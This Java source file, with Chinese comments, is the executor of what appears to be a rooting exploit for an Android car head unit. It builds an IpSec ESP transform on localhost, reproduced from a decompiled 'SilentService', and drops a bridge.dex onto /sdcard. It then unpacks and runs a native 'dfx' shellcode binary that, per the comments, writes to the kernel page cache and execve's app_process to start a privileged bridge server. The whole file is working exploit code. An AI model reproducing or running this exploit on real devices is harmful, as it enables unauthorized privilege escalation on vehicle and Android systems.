package com.c11.cartool;

import android.content.Context;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;

import java.io.File;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.util.ArrayList;
import java.util.List;

/**
 * DF 页缓存写执行器 —— 完整集成版（[v0.5.0]）
 *
 * <h3>★ 完全对齐 df.c11(SilentService) 的原始实现</h3>
 * <p>本类的调用顺序是从 {@code SilentService.attempt()} 的 smali 逐行还原：</p>
 * <pre>
 * 1. IpSecManager mgr = getSystemService("ipsec")
 * 2. UdpEncapsulationSocket sock = mgr.openUdpEncapsulationSocket()   ← 无参！系统分配端口
 * 3. SecurityParameterIndex spi = mgr.allocateSecurityParameterIndex(127.0.0.1)
 * 4. byte[] aesKey = new byte[32]; SecureRandom.nextBytes(aesKey)     ← AES-256
 * 5. ★ senderPort 探测：new DatagramSocket().getLocalPort() 然后 close()
 * 6. IpSecTransform tf = new IpSecTransform.Builder(ctx)
 *       .setEncryption(new IpSecAlgorithm("cbc(aes)", aesKey))
 *       .setIpv4Encapsulation(sock, encapPort)     ← ★★★ 这一步不能少！
 *       .buildTransportModeTransform(127.0.0.1, spi)
 * 7. 执行 native：<apk nativeLib>/libdfroot.so
 *       --encap-port &lt;sock.getPort()&gt; --sender-port &lt;senderPort&gt;
 *       --spi &lt;spi.getSpi()&gt; --aes-key &lt;hex(aesKey)&gt;
 * </pre>
 *
 * <h3>与之前版本的关键差异（之前失败的原因）</h3>
 * <ol>
 *   <li>★ 之前漏了 {@code setIpv4Encapsulation} —— 这是 ESP 封装的核心配置</li>
 *   <li>★ encap-port 应该用 {@code sock.getPort()}（IpSecManager 分配的），
 *       不是硬编码 4500</li>
 *   <li>★ sender-port 是【独立的空闲端口】，不是苏 encap-port 相同</li>
 * </ol>
 *
 * <h3>安全</h3>
 * <p>纯页缓存写：不写磁盘，重启即恢复。符合"不改系统分区"红线。</p>
 */
public final class DfExecutor {

    private static final String TAG = "DfExec";

    /** native 库名（打包进 APK 的 lib/arm64-v8a/） */
    public static final String NATIVE_LIB = "libdfroot.so";

    public static final class Result {
        public boolean spiOk;
        public int spi;
        public boolean socketOk;
        public int encapPort;
        public int senderPort;
        public boolean transformOk;
        public String aesKeyHex;
        public String nativePath;
        public String error;
        public String detail;
        public String dfxOut;
    }

    // ★ 保持活跃（transform 必须开着，否则内核无法解 ESP）
    private static IpSecManager.SecurityParameterIndex mSpi;
    private static IpSecManager.UdpEncapsulationSocket mSock;
    private static IpSecTransform mTransform;

    private DfExecutor() { }

    /**
     * 完整执行 DF：建 IpSec（含 setIpv4Encapsulation）→ 调 native。
     *
     * @param ctx   context
     * @param doRun true=执行 native；false=只建环境
     */
    public static synchronized Result execute(Context ctx, boolean doRun) {
        Result r = new Result();
        StringBuilder log = new StringBuilder();
        teardown();

        try {
            IpSecManager mgr = (IpSecManager) ctx.getSystemService(Context.IPSEC_SERVICE);
            if (mgr == null) { r.error = "IpSecManager 不可用"; return r; }

            // 2. ★ 无参 openUdpEncapsulationSocket()（系统分配端口）
            mSock = mgr.openUdpEncapsulationSocket();
            r.socketOk = true;
            r.encapPort = mSock.getPort();
            log.append("encap=").append(r.encapPort);

            // 3. SPI
            mSpi = mgr.allocateSecurityParameterIndex(InetAddress.getByName("127.0.0.1"));
            r.spiOk = true;
            r.spi = mSpi.getSpi();
            log.append(" | spi=").append(r.spi);

            // 4. AES-256 key
            byte[] aesKey = new byte[32];
            new java.security.SecureRandom().nextBytes(aesKey);
            r.aesKeyHex = toHex(aesKey);

            // 5. ★ senderPort：临时 DatagramSocket 探测空闲端口
            r.senderPort = probeFreePort();
            log.append(" | sender=").append(r.senderPort);

            // 6. ★★★ 建 transform（含 setIpv4Encapsulation）
            IpSecTransform.Builder b = new IpSecTransform.Builder(ctx);
            b.setEncryption(new IpSecAlgorithm("cbc(aes)", aesKey));
            b.setIpv4Encapsulation(mSock, r.senderPort);   // ★ 关键！
            mTransform = b.buildTransportModeTransform(
                    InetAddress.getByName("127.0.0.1"), mSpi);
            r.transformOk = true;
            log.append(" | transform=ACTIVE");

            // 7. 调 native
            r.nativePath = resolveNativePath(ctx);
            // ★ 关键：binder 变体的 shellcode 要 execve app_process 加载
            //   CLASSPATH=/sdcard/bridge.dex 里的 df.c11.BridgeServer
            //   所以必须先把这个 dex 释放到 /sdcard/bridge.dex
            prepareBridgeDex(ctx);
            if (doRun && r.nativePath != null) {
                r.dfxOut = runNative(r.nativePath, r.encapPort, r.senderPort,
                        r.spi, r.aesKeyHex);
                log.append(" | native done");
            }
        } catch (Throwable t) {
            r.error = String.valueOf(t);
            log.append(" | ERR=").append(t.getClass().getSimpleName())
               .append(":").append(t.getMessage());
        }
        r.detail = log.toString();
        return r;
    }

    /**
     * ★ 释放 bridge.dex 到 /sdcard/bridge.dex。
     *
     * <p>binder 变体的 shellcode 执行：</p>
     * <pre>
     *   execve("/system/bin/app_process",
     *     {"app_process", "/system", "df.c11.BridgeServer", NULL},
     *     {"CLASSPATH=/sdcard/bridge.dex", NULL})
     * </pre>
     *
     * <p>所以必须让 /sdcard/bridge.dex 存在且可读（leapmotor 域有
     * media_rw_data_file 读权限）。</p>
     */
    private static void prepareBridgeDex(Context ctx) {
        try {
            // /sdcard 已存在？直接检查
            File dst = new File("/sdcard/bridge.dex");
            if (dst.exists() && dst.length() > 0) {
                Logger.info(TAG, "bridge.dex 已存在: " + dst.length() + " B");
                return;
            }
            // 从 assets 释放
            java.io.InputStream is = ctx.getAssets().open("bridge.dex");
            java.io.FileOutputStream os = new java.io.FileOutputStream(dst);
            byte[] buf = new byte[8192];
            int n;
            while ((n = is.read(buf)) > 0) os.write(buf, 0, n);
            is.close();
            os.close();
            Logger.info(TAG, "bridge.dex 已释放: " + dst.length() + " B -> " + dst);
        } catch (Throwable t) {
            Logger.warn(TAG, "bridge.dex 释放失败: " + t);
        }
    }

    /** 探测一个空闲 UDP 端口（对齐 SilentService 的 DatagramSocket 用法） */
    private static int probeFreePort() {
        DatagramSocket ds = null;
        try {
            ds = new DatagramSocket();
            return ds.getLocalPort();
        } catch (Throwable t) {
            return 4500;
        } finally {
            try { if (ds != null) ds.close(); } catch (Throwable ignored) { }
        }
    }

    /**
     * 解析 native 可执行文件路径。
     *
     * <p>★ 关键（2026-12-11 实测）：shellinstall 安装的 APK 不会解压
     * {@code lib/arm64-v8a/} 到 nativeLibraryDir（目录为空）。
     * 所以改用【assets 解压】方案：把 dfx 放进 assets，运行时释放到
     * 私有目录（app_data_file 标签，可执行）。</p>
     */
    private static String resolveNativePath(Context ctx) {
        /*
         * ★★★ [v0.5.0] 必须做版本校验！
         *
         * 旧代码只看文件是否存在，导致更新 APK 后
         * assets 里的新 dfx 从来不会被解压 —— 跑的还是旧 shellcode。
         * （上机实测：改了 shellcode 但车上还是旧行为，strings 查不到新字符串）
         *
         * 现在改为：比较 assets 里的长度，不一致就重新解压。
         */
        long assetLen = -1;
        try {
            java.io.InputStream is0 = ctx.getAssets().open("dfx");
            assetLen = is0.available();
            is0.close();
        } catch (Throwable ignored) { }

        try {
            File f = new File(ctx.getFilesDir(), "dfx");
            if (f.exists() && f.canExecute()) {
                long diskLen = f.length();
                if (assetLen <= 0 || diskLen == assetLen) {
                    return f.getAbsolutePath();     // 长度一致 → 用现有的
                }
                Logger.warn(TAG, "dfx 版本不一致（disk=" + diskLen
                        + " asset=" + assetLen + "），重新解压");
                f.delete();
            }
        } catch (Throwable ignored) { }

        // 从 assets 解压
        try {
            File out = new File(ctx.getFilesDir(), "dfx");
            java.io.InputStream is = ctx.getAssets().open("dfx");
            java.io.FileOutputStream os = new java.io.FileOutputStream(out);
            byte[] buf = new byte[65536];
            int n;
            while ((n = is.read(buf)) > 0) os.write(buf, 0, n);
            is.close();
            os.close();
            out.setExecutable(true, false);
            Logger.info(TAG, "dfx 已从 assets 解压: " + out.getAbsolutePath()
                    + " size=" + out.length());
            return out.getAbsolutePath();
        } catch (Throwable t) {
            Logger.warn(TAG, "assets 解压失败: " + t);
        }

        // 兜底
        try {
            File f = new File(ctx.getApplicationInfo().nativeLibraryDir, NATIVE_LIB);
            if (f.exists()) return f.getAbsolutePath();
        } catch (Throwable ignored) { }
        File f = new File("/data/local/tmp/dfx");
        return f.exists() ? f.getAbsolutePath() : null;
    }

    /** 执行 native */
    public static String runNative(String path, int encapPort, int senderPort,
                                   int spi, String aesHex) {
        try {
            String cmd = path
                    + " --encap-port " + encapPort
                    + " --sender-port " + senderPort
                    + " --spi " + spi
                    + " --aes-key " + aesHex;
            Logger.info(TAG, "执行: " + cmd);
            /*
             * ★★★ [v1.0.0 关键修复] 必须用 runDirect，不能用 Sh.run！
             *
             * 原因：Sh.run 会走通道优先级（PumpChannel 最高），
             * 而 PumpChannel.exec() 内部又要调 /api/df-run，
             * 导致【无限递归】：
             *   df-run → PumpChannel → df-run → PumpChannel → ...
             * 表现为 "pump: 无输出（触发可能失败）"。
             *
             * dfx 是底座自己的原生二进制，直接从私有目录执行即可，
             * 不需要经过任何通道。
             */
            Sh.Result r = Sh.runDirect(cmd, 90000);
            return "exit=" + r.exit
                    + "\nout=" + truncate(r.out, 1200)
                    + "\nerr=" + truncate(r.err, 400);
        } catch (Throwable t) {
            return "异常: " + t;
        }
    }

    /** 释放 IpSec 资源 */
    public static synchronized void teardown() {
        try { if (mTransform != null) { mTransform.close(); mTransform = null; } } catch (Throwable ignored) { }
        try { if (mSock != null) { mSock.close(); mSock = null; } } catch (Throwable ignored) { }
        mSpi = null;
    }

    private static String truncate(String s, int n) {
        if (s == null) return "";
        s = s.trim().replace("\n", " | ");
        return s.length() > n ? s.substring(0, n) + "..." : s;
    }

    private static String toHex(byte[] b) {
        StringBuilder sb = new StringBuilder();
        for (byte x : b) sb.append(String.format("%02x", x));
        return sb.toString();
    }
}
